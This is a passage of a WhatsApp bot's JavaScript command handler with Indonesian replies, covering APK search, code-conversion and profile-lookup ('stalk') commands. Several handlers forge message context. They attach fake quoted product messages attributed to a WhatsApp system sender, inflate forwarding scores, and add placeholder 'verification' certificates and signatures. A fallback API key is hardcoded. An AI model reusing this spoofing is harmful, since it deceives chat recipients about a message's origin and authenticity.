        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴀᴘʟɪᴋᴀꜱɪ / ᴘᴀᴄᴋᴀɢᴇ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴏᴘᴇɴᴀᴘᴋ ᴍɪɴᴇᴄʀᴀꜰᴛ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/apk/openapk?apikey=${cukiApiKey}&query=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, `> ⬣ ᴀᴘʟɪᴋᴀꜱɪ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ: \`${text}\``, msg)
            }
            const topApk = results[0]
            const sections = [
              {
                title: '✦ 𝗵𝗮𝘀𝗶𝗹 𝘂𝘁𝗮𝗺𝗮',
                highlight_label: 'ᴅᴏᴡɴʟᴏᴀᴅ',
                rows: [
                  {
                    title: `📥 ${topApk.name}`,
                    id: `${config.prefix}openapk ${topApk.name}`,
                    description: `${topApk.title} | 𝗿𝗮𝘁𝗶𝗻𝗴: ${topApk.rating}`
                  }
                ]
              }
            ]
            if (results.length > 1) {
              sections.push({
                title: '✦ 𝗵𝗮𝘀𝗶𝗹 𝗮𝗹𝘁𝗲𝗿𝗻𝗮𝘁𝗶𝗳',
                highlight_label: 'ʟɪʜᴀᴛ',
                rows: results.slice(1, 6).map(apk => ({
                  title: `📦 ${apk.name}`,
                  id: `${config.prefix}openapk ${apk.name}`,
                  description: `${apk.description.slice(0, 40)}... | ${apk.rating}`
                }))
              })
            }
            let openApkText = `> 乂 *𝗢𝗣𝗘𝗡𝗔𝗣𝗞\n\n`
            openApkText += `╭─[ ✦ *ᴅᴇᴛᴀɪʟ ᴀᴘᴋ* ]\n`
            openApkText += `│ ⬡ ɴᴀᴍᴀ : ${topApk.name}\n`
            openApkText += `│ ⬡ ᴊᴜᴅᴜʟ : ${topApk.title}\n`
            openApkText += `│ ⬡ ʀᴀᴛɪɴɢ : \`${topApk.rating}\`\n`
            openApkText += `│ ⬡ ᴅᴇꜱᴋʀɪᴘꜱɪ : ${topApk.description}\n`
            openApkText += `╰─⬣\n\n`
            openApkText += `ꜱɪʟᴀᴋᴀɴ ᴘɪʟɪʜ ᴀᴘᴋ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ.`
            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topApk.icon.src } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}
            const interactiveOpenApk = {
              body: { text: openApkText.trim() },
              footer: { text: `✦ ᴏᴘᴇɴᴀᴘᴋ sᴇᴀʀᴄʜ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗗𝗔𝗙𝗧𝗔𝗥 𝗔𝗣𝗞 𝗙𝗜𝗟𝗘',
                    button_title: '📥 𝗟𝗜𝗛𝗔𝗧 𝗣𝗜𝗟𝗜𝗛𝗔𝗡'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📥 𝗣𝗜𝗟𝗜𝗛 𝗔𝗣𝗞',
                      sections
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `🌐 ᴅᴏᴡɴʟᴏᴀᴅ ᴠɪᴀ ᴜʀʟ`,
                      url: topApk.href,
                      merchant_url: topApk.href
                    })
                  }
                ]
              }
            }
            const msgOpenApk = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveOpenApk
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgOpenApk.message, { messageId: msgOpenApk.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CONVERTLANG / CONVERTLANGUE ] -----------------------\\

      case 'convertlang':
      case 'convertlangue': {
        const quotedMsg = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedText = quotedMsg ? (quotedMsg.conversation || quotedMsg.extendedTextMessage?.text || quotedMsg.imageMessage?.caption || quotedMsg.videoMessage?.caption || '') : ''
        let codeInput = ''
        let targetLang = ''
        if (quotedText) {
          codeInput = quotedText
          targetLang = text.trim()
        } else {
          const parts = text.split('|').map(s => s.trim())
          targetLang = parts[0]
          codeInput = parts.slice(1).join('|')
        }
        if (!targetLang || !codeInput) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ!\n> ⬡ ᴛᴀɴᴘᴀ ʀᴇᴘʟʏ: `.ᴄᴏnᴠᴇʀᴛʟᴀɴɢ ᴘʏᴛʜᴏɴ | ꜰᴜɴᴄᴛɪᴏɴ ʜᴇʟʟᴏ() { ᴄᴏɴꜱᴏʟᴇ.ʟᴏɢ("ʜᴇʟʟᴏ") }`\n> ⬡ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ᴋᴏᴅᴇ: `.ᴄᴏɴᴠᴇʀᴛʟᴀɴɢ ᴘʏᴛʜᴏɴ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/aicode/convertLangue?apikey=${cukiApiKey}&code=${encodeURIComponent(codeInput)}&to=${encodeURIComponent(targetLang)}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const data = response.data.data
            const meta = data.metadata
            const targetData = data.codeComparison.target
            const explanation = data.analysis.explanation
            let convText = `> 乂 *ᴄᴏɴᴠᴇʀᴛ ʟᴀɴɢᴜᴀɢᴇ*\n\n`
            convText += `╭─[ ✦ *ᴍᴇᴛᴀᴅᴀᴛᴀ* ]\n`
            convText += `│ ⬡ ᴅᴀʀɪ : \`${meta.conversion.from}\`\n`
            convText += `│ ⬡ ᴋᴇ : \`${meta.conversion.to}\`\n`
            convText += `│ ⬡ ᴋᴏᴍᴘʟᴇᴋꜱɪᴛᴀꜱ : \`${meta.conversion.complexityChange}\`\n`
            convText += `╰─⬣\n\n`
            convText += `╭─[ ✦ *ᴘᴇɴᴊᴇʟᴀꜱᴀɴ* ]\n│ ${explanation.split('\n').join('\n│ ')}\n╰─⬣\n\n`
            convText += `╭─[ ✦ *ʀᴇꜱᴜʟᴛ ᴄᴏᴅᴇ* ]\n\`\`\`${targetData.language.toLowerCase()}\n${targetData.code}\n\`\`\`\n╰─⬣`
            await reply(sock, jid, convText, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ PINSTALK / PINTERESTSTALK ] -----------------------\\

            case 'pinstalk':
      case 'pintereststalk': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜꜱᴇʀɴᴀᴍᴇ ᴘɪɴᴛᴇʀᴇꜱᴛ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪꜱᴛᴀʟᴋ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘɪɴꜱᴛᴀʟᴋ ᴅɪᴍꜱ`', msg)
        try {
          const res = await axios.get(`https://api.siputzx.my.id/api/stalk/pinterest?q=${encodeURIComponent(text.trim())}`)
          if (!res.data || !res.data.status || !res.data.data) {
            return reply(sock, jid, '> ⬣ ᴜꜱᴇʀɴᴀᴍᴇ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const user = res.data.data
          const stats = user.stats
          const profileImg = user.image.original || user.image.large || 'https://i.pravatar.cc/300'

          let stalkText = `> 乂 *ᴘɪɴᴛᴇʀᴇꜱᴛ ꜱᴛᴀʟᴋᴇʀ*\n\n`
          stalkText += `╭─[ ✦ *ᴘᴇʀꜰɪʟ ᴘᴇɴɢɢᴜɴᴀ* ]\n`
          stalkText += `│ ⬡ ɴᴀᴍᴀ : \`${user.full_name || '-'}\`\n`
          stalkText += `│ ⬡ ᴜꜱᴇʀɴᴀᴍᴇ : \`@${user.username}\`\n`
          stalkText += `│ ⬡ ɪᴅ : \`${user.id}\`\n`
          stalkText += `│ ⬡ ʙɪᴏ : \`${user.bio || '-'}\`\n`
          stalkText += `│ ⬡ ᴅɪʙᴜᴀᴛ : \`${user.created_at}\`\n`
          stalkText += `╰─⬣\n\n`
          stalkText += `╭─[ ✦ *ꜱᴛᴀᴛɪʜᴇᴀᴅᴇʀꜱᴛɪᴋ ᴀᴋᴜɴ* ]\n`
          stalkText += `│ ⬡ ᴘɪɴꜱ : \`${stats.pins.toLocaleString('id-ID')}\`\n`
          stalkText += `│ ⬡ ʙᴏᴀʀᴅꜱ : \`${stats.boards.toLocaleString('id-ID')}\`\n`
          stalkText += `│ ⬡ ᴘᴇɴɢɪᴋᴜᴛ : \`${stats.followers.toLocaleString('id-ID')}\`\n`
          stalkText += `│ ⬡ ᴅɪɪᴋᴜᴛɪ : \`${stats.following.toLocaleString('id-ID')}\`\n`
          stalkText += `╰─⬣`

          const productQuoted = {
            key: {
              fromMe: false,
              participant: '0@s.whatsapp.net',
              remoteJid: jid
            },
            message: {
              productMessage: {
                product: {
                  productId: "999999999999999",
                  title: "𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 — 𝗣𝗜𝗡𝗧𝗘𝗥𝗘𝗦𝗧",
                  description: `𝗣𝗿𝗼𝗳𝗶𝗹𝗲 𝘀𝘁𝗮𝗹𝗸𝗲𝗿 𝗿𝗲𝘀𝘂𝗹𝘁 𝗳𝗼𝗿 @${user.username}`,
                  currencyCode: "IDR",
                  priceAmount1000: 0,
                  retailerId: "ELYNN_AI_PINTEREST",
                  url: user.profile_url || "https://pinterest.com",
                  productImageCount: 0,
                  firstImageId: ""
                },
                businessOwnerJid: "0@s.whatsapp.net"
              }
            }
          }

          await sock.sendMessage(jid, {
            image: { url: profileImg },
            caption: stalkText.trim(),
            contextInfo: {
              isForwarded: true,
              forwardingScore: 9999999,
              forwardedNewsletterMessageInfo: {
                newsletterJid: config.channelId,
                newsletterName: config.channelName,
                serverMessageId: 143
              }
            }
          }, { quoted: productQuoted })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ GITHUB / GHSTALK ] -----------------------\\

      case 'github':
      case 'ghstalk': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜꜱᴇʀɴᴀᴍᴇ ɢɪᴛʜᴜʙ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɢɪᴛʜᴜʙ ᴏᴄᴛᴏᴄᴀᴛ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/stalk/github?user=${encodeURIComponent(query)}`)
          if (!res.data || !res.data.status || !res.data.data) {
            return reply(sock, jid, '> ⬣ ᴜꜱᴇʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.', msg)
          }
          const d = res.data.data
          await sock.sendMessage(jid, {
            headerText: `> 乂 *𝗚𝗜𝗧𝗛𝗨𝗕 𝗣𝗥𝗢𝗙𝗜𝗟𝗘*`,
            table: [
              ["Profile", "Details"],
              ["Username", d.username],
              ["Nickname", d.nickname || "-"],
              ["Company", d.company || "-"],
              ["Location", d.location || "-"],
              ["Followers", d.followers.toString()],
              ["Following", d.following.toString()],
              ["Repos", d.public_repo.toString()]
            ],
            links: [{ text: "🔗 ᴋᴜɴᴊᴜɴɢɪ ᴘʀᴏꜰɪʟ", url: d.url, title: "𝗚𝗶𝘁𝗛𝘂𝗯 𝗣𝗿𝗼𝗳𝗶𝗹𝗲" }]
          }, { quoted: msg })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ XSTALK ] -----------------------\\

      case 'xstalk': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜꜱᴇʀɴᴀᴍᴇ ᴛᴡɪᴛᴛᴇʀ/x.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴡɪᴛᴛᴇʀ ᴇʟʏɴɴ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/stalk/twitter?user=${encodeURIComponent(query)}`)
          if (!res.data || !res.data.status || !res.data.data) {
            return reply(sock, jid, '> ⬣ ᴜꜱᴇʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.', msg)
          }
          const d = res.data.data
          await sock.sendMessage(jid, {
            headerText: `> 乂 *𝗫 / 𝗧𝗪𝗜𝗧𝗧𝗘𝗥 𝗣𝗥𝗢𝗙𝗜𝗟𝗘*`,
            table: [
              ["Stats", "Count"],
              ["Username", `@${d.username}`],
              ["Name", d.name],
              ["Tweets", d.stats.tweets.toString()],
              ["Followers", d.stats.followers.toString()],
              ["Following", d.stats.following.toString()]
            ],
            links: [{ text: "🔗 ʙᴜᴋᴀ ᴘʀᴏꜰɪʟ", url: `https://x.com/${d.username}`, title: "𝗫 𝗣𝗿𝗼𝗳𝗶𝗹𝗲" }]
          }, { quoted: msg })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ THREADSTALK ] -----------------------\\

      case 'threadstalk': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴜꜱᴇʀɴᴀᴍᴇ ᴛʜʀᴇᴀᴅꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛʜʀᴇᴀᴅꜱ ɢᴏᴏɢʟᴇ`', msg)
        
        try {
          await reactLoading()
          const query = text.trim()
          const neoxrConfig = config?.neoxr || {}
          const apiBase = String(neoxrConfig.apiBase || 'https://api.neoxr.eu/api').replace(/\/$/, '')
          const apiKey = String(neoxrConfig.apiKey || 'yMb35i').trim()

          const res = await axios.get(`${apiBase}/thstalk`, {
            params: { username: query, apikey: apiKey }
          })

          if (!res.data || !res.data.status || !res.data.data) {
            await reactDone()
            return reply(sock, jid, '> ⬣ ᴜꜱᴇʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.', msg)
          }

          const d = res.data.data
          
          // Mengambil foto profil HD jika tersedia, jika tidak ada pakai url default
          const avatarUrl = d.hd_profile_pic_versions?.[0]?.url || d.profile_pic_url || ''
          
          // Membuat link tautan menuju profil Threads pengguna
          const tLinks = [{ 
            text: "🔗 Kunjungi Tautan", 
            url: `https://www.threads.net/@${d.username}`, 
            title: "𝗧𝗵𝗿𝗲𝗮𝗱𝘀 𝗟𝗶𝗻𝗸" 
          }]

          await sock.sendMessage(jid, {
            image: avatarUrl ? { url: avatarUrl } : undefined,
            headerText: `> 乂 *𝗧𝗛𝗥𝗘𝗔𝗗𝗦 𝗣𝗥𝗢𝗙𝗜𝗟Ｅ*`,
            table: [
              ["Info", "Detail"],
              ["Username", `@${d.username}`],
              ["Full Name", d.full_name || "-"],
              ["Bio", d.biography || d.text_app_biography || "-"],
              ["Followers", d.follower_count ? d.follower_count.toLocaleString('id-ID') : "0"],
              ["Verified", d.is_verified ? "Yes ✅" : "No ❌"]
            ],
            links: tLinks
          }, { quoted: msg })

        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg || '> ❌ Terjadi kesalahan pada sistem API.', msg)
        }
        await reactDone()
        break
      }


      //---------------------[ MCPEDL / MCPESEARCH ] -----------------------\\

      case 'mcpedl':
      case 'mcpesearch': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴜᴇʀɪ ᴘᴇɴᴄᴀʀɪᴀɴ ᴍᴄᴘᴇᴅʟ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴄᴘᴇᴅʟ ꜱʜᴀᴅᴇʀꜱ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/s/mcpedl?q=${encodeURIComponent(query)}`)
          if (!res.data || !res.data.status || !res.data.data || res.data.data.length === 0) {
            return reply(sock, jid, '> ⬣ ʜᴀꜱɪʟ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.', msg)
          }
          const results = res.data.data.slice(0, 5)
          const mappedLinks = results.map((v, i) => ({
            text: `📦 ${i+1}. ${v.title} (⭐ ${v.rating})`,
            url: v.link,
            title: v.title
          }))
          await sock.sendMessage(jid, {
            headerText: `> 乂 *𝗠𝗖𝗣𝗘𝗗𝗟 𝗦𝗘𝗔𝗥𝗖𝗛*\n> ⬡ Kueri: \`${query}\``,
            links: mappedLinks
          }, { quoted: msg })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ PIN / PINTEREST ] -----------------------\\

      case 'pin':
      case 'pinterest': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴜᴇʀɪ ᴘᴇɴᴄᴀʀɪᴀɴ ɢᴀᴍʙᴀʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘɪɴ ᴄᴀᴛ`', msg)
        try {
          const query = text.trim()
          const res = await axios.get(`https://api.siputzx.my.id/api/s/pinterest?query=${encodeURIComponent(query)}&type=image`)

          if (!res.data || !res.data.status || !res.data.data || res.data.data.length === 0) {
            return reply(sock, jid, '> ⬣ ɢᴀᴍʙᴀʀ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴀᴛᴀᴜ ᴀᴘɪ ꜱᴇᴅᴀɴɢ ᴇʀʀᴏʀ.', msg)
          }

          const results = res.data.data.slice(0, 4)
          const cards = results.map((item, index) => {
            let cardText = `╭─[ ✦ *ᴘɪɴᴛᴇʀᴇꜱᴛ ${index + 1}* ]\n`
            cardText += `│ ⬡ ᴋᴜᴇʀɪ : \`${query}\`\n`
            cardText += `│ ⬡ ɪᴅ : \`${item.id || '-'}\`\n`
            cardText += `╰─⬣`

            return {
              image: { url: item.image_url },
              caption: cardText,
              nativeFlow: {
                buttons: [
                  {
                    name: 'quick_reply',
                    buttonParamsJson: JSON.stringify({
                      display_text: 'NEXT IMAGE',
                      id: `${prefix}pin ${query}`
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: 'BUKA PIN',
                      url: item.pin
                    })
                  }
                ]
              }
            }
          })

          const productQuoted = {
            key: {
              fromMe: false,
              participant: '0@s.whatsapp.net',
              remoteJid: jid
            },
            message: {
              productMessage: {
                product: {
                  productId: "999999999999999",
                  title: " 𝗳𝗶𝗯𝗿𝗲𝘀 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 — 𝗣𝗜𝗡𝗧𝗘𝗥𝗘𝗦𝗧",
                  description: `𝗦𝗲𝗮𝗿𝗰𝗵 𝗿𝗲𝘀𝘂𝗹𝘁𝘀 𝗳𝗼𝗿 "${query}"`,
                  currencyCode: "IDR",
                  priceAmount1000: 0,
                  retailerId: "ELYNN_AI_PINTEREST_CAROUSEL",
                  url: `https://www.pinterest.com/search/pins/?q=${encodeURIComponent(query)}`,
                  productImageCount: 0,
                  firstImageId: ""
                },
                businessOwnerJid: "0@s.whatsapp.net"
              }
            }
          }

          const carouselMsg = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: {
                  deviceListMetadata: {},
                  deviceListMetadataVersion: 2,
                  botMetadata: {
                    verificationMetadata: {
                      proofs: [
                        {
                          certificateChain: [
                            Buffer.alloc(685, 48),
                            Buffer.alloc(892, 48)
                          ],
                          version: 1,
                          useCase: 1,
                          signature: Buffer.alloc(64, 1)
                        }
                      ]
                    }
                  }
                },
                interactiveMessage: {
                  body: { text: `> 乂 *ᴘɪɴᴛᴇʀᴇꜱᴛ ꜱᴇᴀʀᴄʜ*\n> ⬡ ʜᴀꜱɪʟ ᴘᴇɴᴄᴀʀɪᴀɴ ɢᴀᴍʙᴀʀ ᴜɴᴛᴜᴋ: \`${query}\` (ɢᴇꜱᴇʀ ᴋᴇ ꜱᴀᴍᴘɪɴɢ)` },
                  footer: { text: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' },
                  carouselMessage: {
                    cards: await Promise.all(cards.map(async (card) => {
                      const media = await prepareWAMessageMedia(card, { upload: sock.waUploadToServer })
                      return {
                        header: {
                          imageMessage: media.imageMessage,
                          hasMediaAttachment: true
                        },
                        body: { text: card.caption },
                        nativeFlowMessage: {
                          buttons: card.nativeFlow.buttons
                        }
                      }
                    })),
                    carouselCardType: 1,
                    messageVersion: 1
                  }
                }
              }
            }
          }, { quoted: productQuoted, userJid: sock.user.jid })

          await sock.relayMessage(jid, carouselMsg.message, { messageId: carouselMsg.key.id })
        } catch (err) {
          console.error(err)
          await reply(sock, jid, config.errorMsg, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ JELASKANCODE / JELASKAN ] -----------------------\\

      case 'jelaskancode':
      case 'jelaskan': {
        const quotedMsg = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedText = quotedMsg ? (quotedMsg.conversation || quotedMsg.extendedTextMessage?.text || quotedMsg.imageMessage?.caption || quotedMsg.videoMessage?.caption || '') : ''
        const codeInput = text || quotedText
        if (!codeInput) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴏᴅᴇ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʙᴇʀɪꜱɪ ᴋᴏᴅᴇ ʏᴀɴɢ ᴍᴀᴜ ᴅɪᴊᴇʟᴀꜱᴋᴀɴ.', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/aicode/jelaskancode?apikey=${cukiApiKey}&code=${encodeURIComponent(codeInput)}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const data = response.data.data
            const meta = data.metadata
            const summary = data.explanation.summary
            let expText = `> 乂 *ᴄᴏᴅᴇ ᴇxᴘʟᴀɴᴀᴛɪᴏɴ*\n\n`
            expText += `╭─[ ✦ *ɪɴꜰᴏ* ]\n`
            expText += `│ ⬡ ᴛɪᴛʟᴇ : ${meta.title}\n`
            expText += `│ ⬡ ʙᴀʜᴀꜱᴀ : \`${meta.language}\`\n`
            expText += `│ ⬡ ᴋᴏᴍᴘʟᴇᴋꜱɪᴛᴀꜱ : \`${data.analysis.complexity.level}\`\n`
            expText += `│ ⬡ ʙᴀᴄᴀ : \`${meta.estimatedReadTime}\`\n`
            expText += `╰─⬣\n\n`
            expText += `╭─[ ✦ *ᴘᴇɴᴊᴇʟᴀꜱᴀɴ ʟᴇɴɢᴋᴀᴘ* ]\n│ ${summary.split('\n').join('\n│ ')}\n╰─⬣`
            await reply(sock, jid, expText, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ PROMPT2CODE / P2C ] -----------------------\\

      case 'prompt2code':
      case 'p2c': {
        const parts = text.split('|').map(s => s.trim())
        const promptInput = parts[0]
        const langInput = parts[1] || 'javascript'
        if (!promptInput) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘʀᴏᴍᴘᴛ ᴘᴇʀɪɴᴛᴀʜ ᴜɴᴛᴜᴋ ᴅɪᴊᴀᴅɪᴋᴀɴ ᴋᴏᴅᴇ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘʀᴏᴍᴘᴛ2ᴄᴏᴅᴇ ʙᴜᴀᴛ ꜰᴜɴɢꜱɪ ꜰᴀᴋᴛᴏʀɪᴀʟ | ᴊᴀᴠᴀꜱᴄʀɪᴘᴛ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/aicode/promt2code?apikey=${cukiApiKey}&prompt=${encodeURIComponent(promptInput)}&language=${encodeURIComponent(langInput)}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const resData = response.data.results
            const cleanCode = resData.code.replace(/\\n/g, '\n')
            let p2cText = `> 乂 *ᴘʀᴏᴍᴘᴛ ᴛᴏ ᴄᴏᴅᴇ*\n\n`
            p2cText += `╭─[ ✦ *ɪɴꜰᴏ* ]\n`
            p2cText += `│ ⬡ ᴊᴜᴅᴜʟ : ${resData.title}\n`
            p2cText += `│ ⬡ ʙᴀʜᴀꜱᴀ : \`${resData.language}\`\n`
            p2cText += `╰─⬣\n\n`
            p2cText += `╭─[ ✦ *ᴘᴇɴᴊᴇʟᴀꜱᴀɴ* ]\n│ ${resData.explanation.split('\n').join('\n│ ')}\n╰─⬣\n\n`
            p2cText += `╭─[ ✦ *ɢᴇɴᴇʀᴀᴛᴇᴅ ᴄᴏᴅᴇ* ]\n\`\`\`${resData.language.toLowerCase()}\n${cleanCode}\n\`\`\`\n╰─⬣`
            await reply(sock, jid, p2cText, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ AI / GPT ] -----------------------\\

      case 'ai':
      case 'gpt': {
        const question = String(text || '').trim()

        if (!question) {
          const helpRich = new AIRich(sock)
          helpRich.setTitle('🤖 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜')
          helpRich.setFooter(`${config.botName || 'Elynn AI'} • GPT-5 Mini • Claude fallback`)
          helpRich.addText(
            `Kirim pertanyaan setelah command.

` +
            `Contoh: \`${prefix}${cmd} jelaskan cara kerja internet\``
          )
